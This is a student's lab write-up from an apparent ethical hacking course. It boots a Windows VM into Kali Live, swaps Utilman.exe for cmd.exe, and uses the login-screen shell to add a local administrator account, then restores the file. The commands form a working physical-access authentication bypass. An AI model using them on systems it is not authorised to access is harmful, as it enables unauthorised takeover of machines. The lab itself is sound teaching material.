# Physical Access Lab

## Windows Virtual Machine Creation
1) Download Windows 10 VM

2) Open VMWare Workstation

3) Click File-Open and Browse to the downloaded Windows 10 File

4) Select the Windows 10 OVA File and Open- it will take a bit to import

## Live CD/USB

1) Download Kali Live Boot from https://www.kali.org/get-kali/#kali-platforms

2) From VMWare settings, choose your image as your CD/USB for the Windows Virtual Machine.

![image](https://github.com/JNicholls2026/SEC-335-Eth-Hacking-Pen-Testing/assets/114191684/3d49bfa6-3ea2-4b9f-8530-5fc0e0866be1)

3) Start your Windows VM. As it is starting, press ‘F2’ in order to open BIOS settings.

4) Move to Boot tab and increase the ‘CD-ROM Drive’ to the top of the order:

![image](https://github.com/JNicholls2026/SEC-335-Eth-Hacking-Pen-Testing/assets/114191684/e35994aa-a745-406a-a87c-bd04987d2363)

5) ‘F10’ for save and exit

6) Start your system as ‘Live system’:

![image](https://github.com/JNicholls2026/SEC-335-Eth-Hacking-Pen-Testing/assets/114191684/f9d492ce-ad6e-4127-83bc-23c1a745edda)

**Deliverable-1: Screenshot of your Windows Machine starting with Kali Live. Similar to this:**

![image](https://github.com/JNicholls2026/SEC-335-Eth-Hacking-Pen-Testing/assets/114191684/053345d0-ecb3-48eb-91e5-83a2b3c2ba58)

## Changing Things with Physical Access

7) Find the right command to list disks in kali. It should give a result similar to this:

```
sudo fdisk -l
```

8) Detect the right disk where your Windows OS is installed.

9) Create a directory to mount your disk, and mount the right disk to this directory:

```
mkdir OSMount

mount -o rw /dev/sda2 OSMount
```

10) Change your directory to the System32 directory, where all the OS files are stored:

```
cd OSMount/Windows/System32
```

11) Here,

a) move Utilman.exe to another name

```
mv Utilman.exe Manutil.exe (Can be anything I just made it similar so I don't forget
```

b) copy cmd.exe as Utilman.exe

```
cp cmd.exe Utilman.exe
```

## Utilizing Corrupted Files

12) Shut down VM and start as regular Windows VM

13) Ctrl+U should open terminal (Alternatively, you can click on Ease of Access button):

**Deliverable-2: Screenshot of cmd on the login screen**

![image](https://github.com/JNicholls2026/SEC-335-Eth-Hacking-Pen-Testing/assets/114191684/6877c4bd-3996-4f21-94c9-1a53c31af242)

14) Add a new user called “Kali”:

```
net user kali [Password] /add (Replace [Password] with chosen password
```

15) Add this user as Administrator

```
net localgroup administrators kali /add
```

16) Restart the Windows VM to have the new account listed:

**Deliverable-3: Screenshot of the user “Kali” appearing on the login screen**

![image](https://github.com/JNicholls2026/SEC-335-Eth-Hacking-Pen-Testing/assets/114191684/5e1bc1f8-127c-4e8a-827e-6d96d076bb85)

17) Start your Windows VM as “Kali Live” again and restore Utilman.exe (As an ethical hacker, you can’t break things and leave them broken)

```
rm Utilman.exe

mv Manutil.exe Utilman.exe

ls | grep "cmd.exe"
```

## Reflection

This lab was a rather fun one, it allowed me to apply much of the linux file system knowledge I have learned in my Digital Forensics classes in a more offensive security setting. It was a quite simple explanation of a way someone could gain admin access to a system.